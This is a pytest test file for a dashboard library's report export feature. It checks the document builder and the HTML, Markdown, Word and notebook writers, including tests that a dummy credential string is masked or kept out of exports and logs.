"""Report exports: the document built from a report, and the HTML, Markdown, Word, notebook and PDF writers."""

import ast
import asyncio
import importlib.util
import io
import json
import re
import threading
import types
import typing as t
import zipfile

import duckdb
import pandas as pd
import panel as pn
import param
import pytest

from panel_flowdash import FlowDash, register
from panel_flowdash.export import (
    KPI,
    Chart,
    ExportContext,
    ExportUnavailable,
    Heading,
    Placeholder,
    Section,
    Table,
    Text,
    build_document,
    cell_text,
    check_format,
    export_report,
    export_report_async,
    render_chart,
    table_block,
    write,
)
from panel_flowdash.export.build import PENDING_TEXT, RESTRICTED_TEXT
from panel_flowdash.node_actions import Provenance
from panel_flowdash.ui.report_view import BLOCK_HEIGHT
from panel_flowdash.ui.tile_layout import update_tile
from tests._helpers.fakes import SessionDoc

SECRET = "sk-live-0123456789abcdef"

# vl-convert-python draws the charts; it has no free-threaded (3.14t) build.
needs_vl_convert = pytest.mark.skipif(
    importlib.util.find_spec("vl_convert") is None,
    reason="Drawing charts needs vl-convert-python.",
)


class Credentials:
    """An object whose every textual form gives its secret away."""

    def __str__(self):
        return SECRET

    __repr__ = __str__

    def __format__(self, spec):
        return SECRET


@register(
    page=False,
    component=True,
    title="Sales",
    provides=[
        {"key": "frame", "type": "DataFrame"},
        {"key": "total", "type": "float"},
        {"key": "creds", "type": "any"},
    ],
)
def sales(config):
    config.frame = pd.DataFrame(
        {
            "region": [f"R{i}" for i in range(60)],
            "amount": [i * 1000.5 for i in range(60)],
            "conn": [Credentials()] * 60,
        }
    )
    config.total = 1234.6
    config.creds = Credentials()
    return "sales"


def _spec(frame):
    if frame is None:
        return None
    return {
        "$schema": "https://vega.github.io/schema/vega-lite/v5.json",
        "data": {"values": frame[["region", "amount"]].head(5).to_dict(orient="records")},
        "mark": "bar",
        "encoding": {
            "x": {"field": "region", "type": "nominal"},
            "y": {"field": "amount", "type": "quantitative"},
        },
        "width": "container",
    }


@register(
    page=False,
    component=True,
    title="Bars",
    tags=["view", "chart"],
    extensions=["vega"],
    requires=[{"key": "frame", "type": "DataFrame"}],
)
class bars(pn.viewable.Viewer):
    frame = param.DataFrame(default=None, allow_None=True)

    def __panel__(self):
        return pn.Column(
            pn.ui.Typography("Sales by region", variant="subtitle2"),
            pn.pane.Vega(pn.bind(_spec, self.param.frame)),
            sizing_mode="stretch_width",
        )


@register(page=False, component=True, title="Leak", tags=["view"])
class leak(pn.viewable.Viewer):
    """A view showing an object that holds a credential."""

    def __panel__(self):
        return pn.Column(pn.pane.Str(Credentials()), pn.pane.Markdown("Shown"))


@register(page=False, component=True, title="Own", tags=["view"])
class own(pn.viewable.Viewer):
    """A component exporting itself."""

    def __export__(self, ctx):
        return [Heading("Own heading", 2), Text(f"Rows up to {ctx.max_rows}")]

    def __panel__(self):
        return pn.pane.Markdown("not this")


@register(page=False, component=True, title="Broken", tags=["view"])
class broken(pn.viewable.Viewer):
    def __export__(self, ctx):
        raise RuntimeError(f"password={SECRET}")

    def __panel__(self):
        return pn.pane.Markdown("broken")


@register(page=False, component=True, title="Vault", provides=[{"key": "value", "type": "int"}])
def vault(config):
    config.value = 42
    return "vault"


@register(
    page=False,
    component=True,
    title="Capped",
    provides=[{"key": "frame", "type": "DataFrame"}],
)
class capped(pn.viewable.Viewer):
    """Rows that a run may cut at a row limit, which it then warns about."""

    cut = param.Boolean(default=False)

    @param.output(param.DataFrame)
    def frame(self):
        return pd.DataFrame({"region": ["R0", "R1"], "amount": [1.0, 2.0]})

    def __flowdash_provenance__(self):
        if not self.cut:
            return None
        return {
            "label": "First 2 rows",
            "detail": "The run kept only the first 2 rows.",
            "level": "warning",
        }

    def __panel__(self):
        return pn.pane.Markdown("capped")


COMPONENTS = {
    "E/capped": capped,
    "E/sales": sales,
    "E/bars": bars,
    "E/leak": leak,
    "E/own": own,
    "E/broken": broken,
    "E/vault": vault,
}

DOC = """\
flowdash: 1
title: Sales
turns:
- {id: t1, actor: user, at: '2026-11-22T10:00:00Z'}
- {id: t2, status: pending, question: Which region grew fastest}
- {id: t3, actor: agent, run: r3, at: '2026-11-22T11:00:00Z', question: How much is in the vault}
groups:
  detail: {label: Detail by region}
nodes:
  sales: {component: E/sales, position: [0, 0]}
  kpi: {component: Widgets/KPI, config: {label: Revenue, prefix: '$'}, position: [300, 0]}
  note:
    component: Text/Markdown
    config: {text: 'Total is **{{ value:,.0f }}**'}
    position: [300, 200]
  bars: {component: E/bars, group: detail, position: [600, 0]}
  leak: {component: E/leak, position: [600, 200]}
  own: {component: E/own, position: [600, 400]}
  vault: {component: E/vault, origin: t3, position: [900, 0]}
edges:
- {from: sales.total, to: kpi.value}
- {from: sales.total, to: note.value}
- {from: sales.frame, to: bars.frame}
layout:
  tiles:
  - {node: kpi}
  - {node: note}
  - {node: bars}
  - {node: sales}
  - {node: leak}
  - {node: own}
  - {node: vault}
"""

REPORT = """\
report:
  title: Sales review
  blocks:
  - heading: Summary
  - text: Revenue is {{ sales.total:,.0f }} with {{ sales.creds }}.
  - node: kpi
  - node: note
  - heading: Detail
    page_break: true
  - node: bars
    caption: The first five regions
  - node: sales
    show: table
  - node: vault
  - node: leak
  - node: own
  - turn: t2
"""


def _editor(**params):
    return FlowDash(
        components=COMPONENTS,
        notifications=False,
        user="alice",
        history_coalesce=0,
        **params,
    )


@pytest.fixture
def editor():
    editor = _editor()
    editor.new_dashboard("Sales")
    editor.import_dashboard(DOC + REPORT)
    yield editor
    editor.dispose()


@pytest.fixture
def restricted(editor):
    """The same dashboard, opened by someone who may not use the Vault component."""
    other = _editor(authorize_component=lambda entry: entry.app_id != "E/vault")
    other.load_model(editor.to_model())
    yield other
    other.dispose()


def _sections(document):
    return {b.title: b for b in document.blocks if isinstance(b, Section)}


def _texts(data: bytes, format: str) -> str:
    """Return every text part of an exported file, a Word file's XML parts included."""
    if format == "docx":
        with zipfile.ZipFile(io.BytesIO(data)) as archive:
            return "\n".join(
                archive.read(name).decode("utf-8", "replace")
                for name in archive.namelist()
                if name.endswith((".xml", ".rels"))
            )
    return data.decode("utf-8")


class TestDocument:
    def test_report_blocks_become_sections_and_blocks(self, editor):
        document = build_document(editor)
        assert document.title == "Sales review"
        summary, detail = _sections(document)["Summary"], _sections(document)["Detail"]
        assert not summary.page_break_before and detail.page_break_before
        text, kpi, note = summary.blocks
        assert text == Text("Revenue is 1,235 with Credentials.")
        assert kpi == KPI(label="Revenue", value="$1,234.60", node="kpi")
        assert note == Text("Total is **1,235**", node="note")

    @needs_vl_convert
    def test_nodes_export_through_hooks_views_and_tables(self, editor):
        blocks = _sections(build_document(editor))["Detail"].blocks
        title, chart, table, vault, *rest = blocks
        assert title == Text("**Sales by region**", node="bars")
        assert isinstance(chart, Chart) and chart.caption == "The first five regions"
        assert chart.svg.lstrip().startswith("<svg") and chart.png.startswith(b"\x89PNG")
        assert isinstance(table, Table) and table.node == "sales"
        assert table.columns == ["region", "amount", "conn"]
        assert len(table.rows) == 50 and table.total_rows == 60
        assert table.rows[2] == ["R2", "2,001", "Credentials"]
        assert vault.node == "vault" and not isinstance(vault, Placeholder)
        assert Heading("Own heading", 2) in rest and Text("Rows up to 50", node="own") in rest

    @needs_vl_convert
    def test_charts_are_drawn_only_as_the_format_needs(self, editor):
        chart = next(b for b in build_document(editor, "html").walk() if isinstance(b, Chart))
        assert chart.svg and chart.png is None
        chart = next(b for b in build_document(editor, "docx").walk() if isinstance(b, Chart))
        assert chart.png and chart.svg is None

    def test_pending_questions_are_left_out_or_listed_never_run(self, editor):
        ran = []
        editor.run_pending = ran.append
        assert not any(
            isinstance(b, Placeholder) and b.reason == PENDING_TEXT
            for b in build_document(editor).walk()
        )
        document = build_document(editor, include_pending=True)
        pending = [b for b in document.walk() if getattr(b, "reason", None) == PENDING_TEXT]
        assert [b.title for b in pending] == ["Which region grew fastest"]
        assert ran == []

    def test_restricted_nodes_become_placeholders(self, restricted):
        document = build_document(restricted)
        vault = [b for b in document.walk() if getattr(b, "node", None) == "vault"]
        assert vault == [Placeholder(RESTRICTED_TEXT, node="vault")]

    def test_a_failing_hook_is_left_out_without_its_message(self, editor):
        editor.add_component("E/broken", instance_id="broken")
        editor.set_report({"blocks": [{"node": "broken"}]})
        (block,) = build_document(editor).blocks
        assert block == Placeholder("This item could not be exported.", node="broken")

    def test_derived_report_exports_groups_as_sections(self, editor):
        editor.set_report(None)
        document = build_document(editor)
        assert document.title == "Sales"
        assert "Detail by region" in _sections(document)

    def test_provenance_lists_generation_time_and_filters(self, editor):
        document = build_document(editor)
        assert document.provenance.dashboard == "Sales"
        assert document.provenance.generator.startswith("panel-flowdash ")
        assert document.provenance.generated_at.tzinfo is not None
        assert json.dumps(document.to_dict())

    def test_provenance_lists_parameters_with_credentials_masked(self, editor):
        editor.declare_parameter("caption", "kpi", "caption", type="uri")
        item = next(i for i in editor._tile_items if i["instance_id"] == "kpi")
        item["config"]["caption"] = f"postgresql://bob:{SECRET}@db/sales"
        (parameter,) = build_document(editor).provenance.parameters
        assert parameter == ("caption", "postgresql://bob:***@db/sales")

    async def test_export_waits_for_pending_view_even_with_stable_outputs(
        self, editor, monkeypatch
    ):
        from panel_flowdash.export import build

        node = editor.add_component("Views/Table")
        table = editor._component_instances[node]
        editor.set_report({"blocks": [{"node": node}]})
        doc = SessionDoc()
        tasks = []
        loop = asyncio.get_running_loop()
        started, release = asyncio.Event(), threading.Event()

        def read(value):
            loop.call_soon_threadsafe(started.set)
            release.wait()
            return value

        async def poll(delay):
            if not started.is_set():
                await started.wait()
            else:
                release.set()
                await asyncio.gather(*tasks)
                doc.run_ticks()

        with duckdb.connect() as connection, monkeypatch.context() as patch:
            patch.setattr(type(pn.state), "curdoc", property(lambda self: doc))
            patch.setattr(
                pn.state, "execute", lambda run: tasks.append(asyncio.create_task(run()))
            )
            patch.setattr(build, "asyncio", types.SimpleNamespace(sleep=poll))
            connection.create_function(
                "read_value", read, ["INTEGER"], "INTEGER", side_effects=True
            )
            table.data = connection.sql("SELECT read_value(42) AS x")
            try:
                assert await build.wait_for_outputs(editor, quiet=0)
                assert table._rendered is not None
                (block,) = build_document(editor).blocks
                assert block.rows == [["42"]]
            finally:
                release.set()
                await asyncio.gather(*tasks)

    @needs_vl_convert
    @pytest.mark.parametrize("format", ["html", "md"])
    async def test_async_export_draws_charts_off_the_loop(self, editor, monkeypatch, format):
        from panel_flowdash.export import build

        loop_thread = threading.get_ident()
        threads = []
        convert = build._convert

        def draw(*args, **kwargs):
            threads.append(threading.get_ident())
            return convert(*args, **kwargs)

        monkeypatch.setattr(build, "_convert", draw)
        file = await export_report_async(editor, format, timeout=0)
        chart = next(b for b in file.document.walk() if isinstance(b, Chart))
        assert chart.caption == "The first five regions"
        assert chart.svg if format == "html" else chart.png
        assert threads and loop_thread not in threads

    @needs_vl_convert
    async def test_async_document_draws_both_chart_formats_by_default(self, editor):
        from panel_flowdash.export.build import build_document_async

        document = await build_document_async(editor)
        chart = next(b for b in document.walk() if isinstance(b, Chart))
        assert chart.svg and chart.png

    async def test_async_export_keeps_the_caption_when_drawing_fails(self, editor, monkeypatch):
        from panel_flowdash.export import build

        def fail(*args, **kwargs):
            raise ValueError("Invalid chart")

        monkeypatch.setattr(build, "_convert", fail)
        file = await export_report_async(editor, "html", timeout=0)
        assert b"The first five regions" in file.data
        assert any(isinstance(b, Placeholder) for b in file.document.walk())

    async def test_async_export_waits_for_outputs(self, editor):
        file = await export_report_async(editor, "md", timeout=2)
        assert file.filename == "Sales_review.md"
        assert file.data.decode().startswith("# Sales review")


CAPPED = Provenance(
    "First 100,000 rows",
    "The analysis ran on only the first 100,000 rows of its input.",
    "capped",
    level="warning",
)

CAPPED_DOC = """\
flowdash: 1
title: Capped
nodes:
  rows: {component: E/capped, position: [0, 0]}
  bars: {component: E/bars, position: [300, 0]}
edges:
- {from: rows.frame, to: bars.frame}
layout:
  tiles:
  - {node: bars}
report:
  title: Capped review
  blocks:
  - node: bars
"""


def _report_warnings(editor):
    return [
        o
        for o in editor.report_view._blocks.select()
        if "fd-report-provenance-warning" in getattr(o, "css_classes", [])
    ]


@pytest.fixture
def capped(editor, monkeypatch):
    """The dashboard, with the bars' numbers cut at a row limit and the KPI's from a metric."""
    found = {"bars": CAPPED, "kpi": Provenance("Metric: revenue", "Revenue", "metric")}
    monkeypatch.setattr(
        editor, "_provenances", lambda iid: iter([(found[iid], iid)] if iid in found else [])
    )
    return editor


class TestWarningProvenance:
    NOTE = "Warning: First 100,000 rows. The analysis ran on only the first 100,000 rows"

    @needs_vl_convert
    def test_a_warning_joins_the_caption_and_other_provenance_does_not(self, capped):
        document = build_document(capped)
        chart = next(b for b in document.walk() if isinstance(b, Chart))
        assert chart.caption.startswith("The first five regions. " + self.NOTE)
        assert not any("Metric: revenue" in getattr(b, "markdown", "") for b in document.walk())

    def test_html_and_markdown_exports_say_it(self, capped):
        assert self.NOTE in export_report(capped, "html").data.decode()
        assert self.NOTE in export_report(capped, "md").data.decode()

    def test_the_report_view_captions_it(self, capped):
        capped.editable = False
        capped.surface = "report"
        warnings = _report_warnings(capped)
        assert len(warnings) == 1
        chip, detail = warnings[0].objects
        assert chip.label == "First 100,000 rows" and chip.icon == "warning"
        assert chip.sx["& .MuiChip-icon"]["color"] == "warning.main"
        assert "first 100,000 rows of its input" in detail.object

    @pytest.fixture
    def cut(self):
        editor = _editor()
        editor.new_dashboard("Capped")
        editor.import_dashboard(CAPPED_DOC)
        editor.editable = False
        editor.surface = "report"
        yield editor
        editor.dispose()

    def test_the_report_rebuilds_when_a_run_comes_to_warn(self, cut, monkeypatch):
        view = cut.report_view
        assert _report_warnings(cut) == []
        syncs = []
        sync = view.sync
        monkeypatch.setattr(view, "sync", lambda: (syncs.append(1), sync())[1])
        # A refresh that changes no warning leaves the report as it is.
        cut.refresh_provenance(["rows"])
        assert syncs == []
        cut._component_instances["rows"].cut = True
        cut.refresh_provenance(["rows"])
        assert len(syncs) == 1
        (warning,) = _report_warnings(cut)
        assert warning.objects[0].label == "First 2 rows"
        cut.refresh_provenance()
        assert len(syncs) == 1
        assert "Warning: First 2 rows. The run kept only the first 2 rows." in (
            export_report(cut, "md").data.decode()
        )

    def test_a_restricted_node_shows_no_warning(self, cut, monkeypatch):
        cut._component_instances["rows"].cut = True
        monkeypatch.setattr(type(cut), "_node_restricted", lambda self, iid: iid == "bars")
        cut.report_view.sync()
        assert _report_warnings(cut) == []
        assert "First 2 rows" not in export_report(cut, "md").data.decode()


@register(page=False, component=True, title="Drawn", tags=["view"])
class drawn(pn.viewable.Viewer):
    """A component drawing its own image, recording what its export hook is told."""

    seen: t.ClassVar[list] = []

    def __export__(self, ctx):
        drawn.seen.append((ctx.node, ctx.format, ctx.width, ctx.height, ctx.dpi))
        return Text(f"{ctx.width_in:.2f} x {ctx.height_in:.2f} in at {ctx.dpi} dpi")

    def __panel__(self):
        return pn.pane.Markdown("drawn")


@register(page=False, component=True, title="Hinted", tags=["view"], default_size={"height": 260})
class hinted(drawn):
    """A drawn component whose registration gives its height."""


@register(page=False, component=True, title="Old hook", tags=["view"])
class old_hook(pn.viewable.Viewer):
    """A component whose export hook reads only what the first ExportContext had."""

    def __export__(self, ctx):
        return Text(f"{ctx.format} {ctx.max_rows} {ctx.node}")

    def __panel__(self):
        return pn.pane.Markdown("old")


SIZED_DOC = """\
flowdash: 1
title: Sized
nodes:
  wide: {component: E/drawn, position: [0, 0]}
  tall: {component: E/drawn, position: [300, 0]}
  tiled: {component: E/drawn, position: [600, 0]}
  plain: {component: E/drawn, position: [900, 0]}
  old: {component: E/old_hook, position: [1200, 0]}
  hinted: {component: E/hinted, position: [1500, 0]}
layout:
  tiles:
  - {node: wide}
  - {node: tall}
  - {node: tiled, height: 390}
  - {node: plain}
  - {node: old}
  - {node: hinted}
report:
  title: Sized
  blocks:
  - {node: wide, height: 195}
  - {node: tall, height: 3000}
  - {node: tiled}
  - {node: plain}
  - {node: old}
  - {node: hinted}
"""


class TestBlockSize:
    @pytest.fixture
    def sized(self):
        editor = FlowDash(
            components={"E/drawn": drawn, "E/old_hook": old_hook, "E/hinted": hinted},
            notifications=False,
            history_coalesce=0,
        )
        editor.new_dashboard("Sized")
        editor.import_dashboard(SIZED_DOC)
        drawn.seen.clear()
        yield editor
        editor.dispose()

    def _seen(self, editor, format):
        drawn.seen.clear()
        build_document(editor, format)
        return {node: (w, h, dpi) for node, f, w, h, dpi in drawn.seen if f == format}

    @pytest.mark.parametrize(
        ("format", "width", "dpi", "page"),
        [
            ("html", 960, 144, None),
            (None, 960, 144, None),
            ("md", 960, 144, None),
            ("ipynb", 960, 144, None),
            ("pdf", 673, 200, 986),
            ("docx", 576, 200, 864),
        ],
    )
    def test_a_hook_is_told_its_blocks_size_and_resolution(self, sized, format, width, dpi, page):
        seen = self._seen(sized, format)
        # The report column is 960 px wide: a block keeps its shape at the format's width.
        assert seen["wide"] == (width, round(195 * width / 960), dpi)
        assert seen["tiled"] == (width, round(390 * width / 960), dpi)
        assert seen["plain"] == (width, round(BLOCK_HEIGHT * width / 960), dpi)
        assert seen["hinted"] == (width, round(260 * width / 960), dpi)
        tall = round(3000 * width / 960)
        assert seen["tall"] == (width, min(tall, page) if page else tall, dpi)

    def test_word_pictures_are_drawn_at_the_width_hooks_are_told(self):
        from panel_flowdash.export.docx import CHART_WIDTH

        assert ExportContext(format="docx").width_in == CHART_WIDTH == 6

    def test_the_html_column_and_pdf_margins_are_the_pages_geometry(self):
        from panel_flowdash.export.html import STYLESHEET as CSS

        # The reading width inside a 24 px gutter either side.
        assert "max-width: 1008px" in CSS and "padding: 48px 24px 64px" in CSS
        assert "@page { size: A4; margin: 18mm 16mm; }" in CSS
        assert "main { max-width: none; padding: 0; }" in CSS

    def test_the_html_type_sizes_are_steps_of_the_type_scale(self):
        from panel_flowdash.export.html import STYLESHEET as CSS
        from panel_flowdash.ui.tokens import TYPE

        sizes = set(re.findall(r"font-size: ([\d.]+rem)", CSS))
        assert sizes == {
            TYPE[step].size for step in ("title-lg", "title-md", "title-sm", "text-md")
        }
        for tag, step in (("h1", "title-lg"), ("h2", "title-md"), ("h3", "title-sm")):
            assert f"\n{tag} {{ font-size: {TYPE[step].size}; }}" in CSS
        assert "$" not in CSS

    def test_a_hook_written_before_the_size_still_exports(self, sized):
        for format in ("html", "pdf", "docx"):
            old = next(b for b in build_document(sized, format).walk() if b.node == "old")
            assert old == Text(f"{format} 50 old", node="old")

    def test_a_context_made_by_hand_takes_its_formats_page(self):
        ctx = ExportContext("pdf", 10, "n", [])
        assert (ctx.width, ctx.dpi) == (673, 200) and ctx.height > 0
        assert ExportContext(width=300, height=150, dpi=96).width_in == 300 / 96

    @pytest.mark.parametrize("format,expected_dpi", [("html", 144), ("pdf", 200), ("docx", 200)])
    def test_matplotlib_and_holoviews_use_format_dpi(self, format, expected_dpi, monkeypatch):
        plt = pytest.importorskip("matplotlib.pyplot")
        hv = pytest.importorskip("holoviews")
        np = pytest.importorskip("numpy")
        hv.extension("bokeh", logo=False)
        from panel_flowdash.export.build import _ViewReader

        seen: list[int | None] = []
        orig_savefig = plt.Figure.savefig

        def spy(self, *args, **kwargs):
            seen.append(kwargs.get("dpi"))
            return orig_savefig(self, *args, **kwargs)

        monkeypatch.setattr(plt.Figure, "savefig", spy)

        fig, ax = plt.subplots(figsize=(2, 2))
        ax.plot([0, 1], [0, 1])
        try:
            mpl_reader = _ViewReader(ExportContext(format=format))
            mpl_reader.read(pn.ui.Matplotlib(fig))
            assert len(mpl_reader.blocks) == 1 and isinstance(mpl_reader.blocks[0], Chart)

            hv_reader = _ViewReader(ExportContext(format=format))
            hv_reader.read(pn.ui.HoloViews(hv.Image(np.zeros((4, 4)))))
            assert len(hv_reader.blocks) == 1 and isinstance(hv_reader.blocks[0], Chart)
        finally:
            plt.close(fig)

        assert seen == [expected_dpi, expected_dpi]


class TestHelpers:
    def test_cell_text(self):
        assert cell_text(None) == cell_text(float("nan")) == ""
        assert cell_text(2012) == "2012"
        assert cell_text(1234567.891) == "1,234,567.89"
        assert cell_text(0.256) == "0.256"
        assert cell_text(Credentials()) == "Credentials"
        assert cell_text("x" * 600).endswith("…")

    def test_year_columns_have_no_separators(self):
        block = table_block(pd.DataFrame({"year": [2012.0, None], "mw": [2012.0, 12.5]}))
        assert block.rows == [["2012", "2,012"], ["", "12.5"]]

    def test_table_block_caps_rows(self):
        block = table_block(pd.DataFrame({"a": range(10)}), 3)
        assert block.rows == [["0"], ["1"], ["2"]] and block.total_rows == 10
        assert isinstance(table_block("text"), Placeholder)

    def test_table_block_reports_failing_query_without_leaking_error(self, caplog):
        from panel_flowdash.export.build import FAILED_TEXT
        from panel_flowdash.queryable import NarwhalsQueryable

        class BadQueryable(NarwhalsQueryable):
            def to_frame(self, *args, **kwargs):
                raise RuntimeError(f"duckdb boom token={SECRET}")

        with caplog.at_level("WARNING", logger="panel_flowdash"):
            block = table_block(BadQueryable(pd.DataFrame({"a": [1]})))

        assert isinstance(block, Placeholder)
        assert block.reason == FAILED_TEXT
        assert SECRET not in block.reason
        assert any("Could not read a table" in r.message for r in caplog.records)
        assert all(SECRET not in r.message for r in caplog.records)

    def test_table_block_leaves_total_unknown_when_count_fails(self, monkeypatch, caplog):
        import datetime as dt

        pl = pytest.importorskip("polars")
        nw = pytest.importorskip("narwhals")
        from panel_flowdash.export.document import ExportDocument, Provenance, table_rows_note
        from panel_flowdash.export.docx import write_docx
        from panel_flowdash.export.html import write_html
        from panel_flowdash.export.markdown import write_markdown
        from panel_flowdash.export.notebook import _outputs, write_notebook
        from panel_flowdash.queryable import NarwhalsQueryable

        q = NarwhalsQueryable(pl.DataFrame({"a": range(100)}).lazy())

        def boom(self, *args, **kwargs):
            raise RuntimeError(f"count failed password={SECRET}")

        monkeypatch.setattr(nw.LazyFrame, "select", boom)
        with caplog.at_level("WARNING", logger="panel_flowdash"):
            block = table_block(q, 5)

        assert isinstance(block, Table)
        assert len(block.rows) == 5
        assert block.total_rows is None
        assert any("Could not count rows" in r.message for r in caplog.records)
        assert all(SECRET not in r.message for r in caplog.records)

        doc = ExportDocument(
            title="Unknown count",
            provenance=Provenance(
                dashboard="Unknown count",
                generated_at=dt.datetime(2026, 1, 1, tzinfo=dt.UTC),
            ),
            blocks=[block],
        )
        note = "Showing 5 rows (total unknown)."
        assert note in write_html(doc)
        assert note in write_markdown(doc)
        if importlib.util.find_spec("docx"):
            word = pytest.importorskip("docx").Document(io.BytesIO(write_docx(doc)))
            assert any(note in p.text for p in word.paragraphs)
        if importlib.util.find_spec("nbformat"):
            nbformat = pytest.importorskip("nbformat")
            nb = json.loads(write_notebook(doc))
            assert any(note in "".join(cell.get("source", [])) for cell in nb["cells"])
            (output,) = _outputs(nbformat, block)
            assert output["data"]["text/plain"] == note
            assert note in output["data"]["text/html"]

        short = NarwhalsQueryable(pl.DataFrame({"a": range(3)}).lazy())
        short_block = table_block(short, 5)
        assert isinstance(short_block, Table)
        assert len(short_block.rows) == 3
        assert short_block.total_rows == 3
        assert table_rows_note(short_block) == ""
        short_doc = ExportDocument(
            title="Short count",
            provenance=Provenance(
                dashboard="Short count",
                generated_at=dt.datetime(2026, 1, 1, tzinfo=dt.UTC),
            ),
            blocks=[short_block],
        )
        assert "total unknown" not in write_html(short_doc)
        assert "total unknown" not in write_markdown(short_doc)

    @pytest.mark.parametrize(
        "value,expected",
        [
            (object(), "An object is not a table, so it is not included."),
            (42, "An int is not a table, so it is not included."),
            ("text", "A str is not a table, so it is not included."),
        ],
    )
    def test_table_block_uses_correct_article(self, value, expected):
        block = table_block(value)
        assert isinstance(block, Placeholder)
        assert block.reason == expected

    def test_charts_loading_urls_are_not_drawn(self):
        spec = {"data": {"url": "https://example.com/data.csv"}, "mark": "bar"}
        assert isinstance(render_chart(spec), Placeholder)
        image = {"data": {"values": [{"u": "x"}]}, "mark": "image"}
        assert isinstance(render_chart(image), Placeholder)

    def test_unknown_format(self):
        with pytest.raises(ValueError, match="Unknown export format"):
            check_format("pptx")
        assert check_format(".DOCX").name == "docx"


class TestWriters:
    @needs_vl_convert
    def test_html(self, editor):
        page = export_report(editor, "html").data.decode()
        assert page.startswith("<!doctype html>")
        assert "<title>Sales review</title>" in page and "@media print" in page
        assert 'class="fd-section fd-page-break"' in page
        assert "data:image/svg+xml;base64," in page
        assert "<th>region</th>" in page and "First 50 of 60 rows." in page
        assert '<div class="fd-kpi-value">$1,234.60</div>' in page
        assert "Generated " in page and "<script" not in page

    def test_a_heading_and_subtitle_share_one_width_limit(self):
        editor = FlowDash(notifications=False, compact_rows=True)
        editor.import_dashboard("""\
flowdash: 1
title: Results
nodes:
  title: {component: Text/Heading, position: [0, 0], config: {text: Revenue, subtitle: Monthly}}
report:
  blocks:
  - node: title
    caption: Preliminary
""")
        document = build_document(editor, "html")
        assert set(document.compact_groups) == {"title"}
        assert {block.node for block in document.blocks} == {"title"}
        page = export_report(editor, "html").data.decode()
        assert page.count('class="fd-compact"') == 1
        assert "Revenue" in page and "Monthly" in page and "Preliminary" in page

    @pytest.mark.parametrize(
        ("component", "config"),
        [
            ("Text/Notes", {"text": "Revenue grew in all regions. " * 15}),
            ("Text/Markdown", {"text": "First quarter\nSecond quarter"}),
            ("Text/Heading", {"text": "Results", "subtitle": "By region and quarter " * 6}),
        ],
    )
    def test_static_html_keeps_long_or_multiline_text_out_of_kpi_rows(self, component, config):
        editor = FlowDash(notifications=False, compact_rows=True)
        editor.import_dashboard(f"""\
flowdash: 1
title: Results
nodes:
  a: {{component: Widgets/KPI, position: [0, 0]}}
  b: {{component: Widgets/KPI, position: [300, 0]}}
  note: {{component: {component}, position: [0, 200], config: {json.dumps(config)}}}
layout:
  tiles:
  - {{node: a, width: 50}}
  - {{node: b, width: 50}}
  - {{node: note, width: 100}}
""")
        groups = build_document(editor, "html").compact_groups
        assert set(groups) == {"a", "b"}
        assert groups["a"] == groups["b"]

        update_tile(editor, "note", max_width=240)
        groups = build_document(editor, "html").compact_groups
        assert groups["a"] == groups["b"] == groups["note"]
        assert groups["note"].maximum == 240

    def test_static_html_uses_the_widest_declared_width_unless_capped(self):
        @register(page=False, component=True)
        def fixed(config):
            return pn.pane.Markdown("42", width=315)

        editor = FlowDash({"Test/Fixed": fixed}, notifications=False, compact_rows=True)
        editor.import_dashboard("""\
flowdash: 1
title: Results
nodes:
  a: {component: Widgets/KPI, position: [0, 0]}
  b: {component: Test/Fixed, position: [300, 0]}
  c: {component: Text/Notes, position: [600, 0]}
layout:
  tiles:
  - {node: a, width: 100}
  - {node: b, width: 100}
  - {node: c, width: 100}
""")
        groups = build_document(editor, "html").compact_groups
        assert groups["a"] == groups["b"] == groups["c"]
        assert groups["a"].minimum == groups["a"].maximum == 315
        update_tile(editor, "c", max_width=200)
        groups = build_document(editor, "html").compact_groups
        assert groups["a"].minimum == groups["a"].maximum == 200

    def test_compact_groups_restart_after_a_chart_in_static_html(self, editor):
        editor.set_report({"blocks": [{"node": "note"}, {"node": "bars"}, {"node": "kpi"}]})
        editor.settings.compact_rows = True
        page = export_report(editor, "html").data.decode()
        assert page.count('class="fd-compact"') == 2
        assert "<script" not in page
        editor.settings.compact_rows = False
        assert 'class="fd-compact"' not in export_report(editor, "html").data.decode()

    @needs_vl_convert
    def test_markdown(self, editor):
        text = export_report(editor, "md", include_pending=True).data.decode()
        assert text.startswith("# Sales review\n")
        assert "## Summary" in text and "## Detail" in text
        assert "**Revenue:** \\$1,234.60" in text
        assert "| region | amount | conn |" in text and "| R2 | 2,001 | Credentials |" in text
        assert "![Chart](data:image/png;base64," in text
        assert "> **Which region grew fastest**: *Not answered yet.*" in text

    @needs_vl_convert
    def test_docx(self, editor):
        docx = pytest.importorskip("docx")
        file = export_report(editor, "docx")
        assert file.filename == "Sales_review.docx"
        doc = docx.Document(io.BytesIO(file.data))
        headings = [
            p.text for p in doc.paragraphs if p.style.name.startswith(("Heading", "Title"))
        ]
        assert headings[:3] == ["Sales review", "Summary", "Detail"]
        assert "Own heading" in headings
        (table,) = doc.tables
        assert len(table.rows) == 51 and table.rows[0].cells[0].text == "region"
        assert len(doc.inline_shapes) == 1
        assert any("First 50 of 60 rows." in p.text for p in doc.paragraphs)
        assert doc.core_properties.title == "Sales review"

    @needs_vl_convert
    def test_docx_respects_max_rows_above_50(self, editor):
        docx = pytest.importorskip("docx")
        from panel_flowdash.export.docx import add_table

        file = export_report(editor, "docx", max_rows=200)
        doc = docx.Document(io.BytesIO(file.data))
        (table,) = doc.tables
        assert len(table.rows) == 61
        assert not any("First 50" in p.text for p in doc.paragraphs)

        standalone = docx.Document()
        add_table(
            standalone, Table(columns=["x"], rows=[[str(i)] for i in range(120)], total_rows=120)
        )
        assert len(standalone.tables[0].rows) == 121
        assert not any("First 50" in p.text for p in standalone.paragraphs)

    @needs_vl_convert
    def test_notebook(self, editor):
        nbformat = pytest.importorskip("nbformat")
        notebook = nbformat.reads(export_report(editor, "ipynb").data.decode(), as_version=4)
        nbformat.validate(notebook)
        cells = notebook.cells
        assert cells[0].cell_type == "markdown" and cells[0].source.startswith("# Sales review")
        assert "load_dashboard(DASHBOARD)" in cells[1].source
        assert "component: E/bars" in cells[1].source
        bars = next(c for c in cells if c.source == 'show_node(dashboard, "bars")')
        assert any("image/png" in output.data for output in bars.outputs)
        table = next(c for c in cells if c.source == 'show_node(dashboard, "sales")')
        assert "<th>region</th>" in table.outputs[0].data["text/html"]

    def test_notebook_loads_the_dashboard_it_embeds(self, editor):
        pytest.importorskip("nbformat")
        from panel_flowdash.export import load_dashboard, show_node
        from panel_flowdash.export.notebook import preamble

        text = export_report(editor, "ipynb").data.decode()
        source = json.loads(text)["cells"][1]["source"]
        source = "".join(source) if isinstance(source, list) else source
        assert preamble(None) in source
        namespace = {}
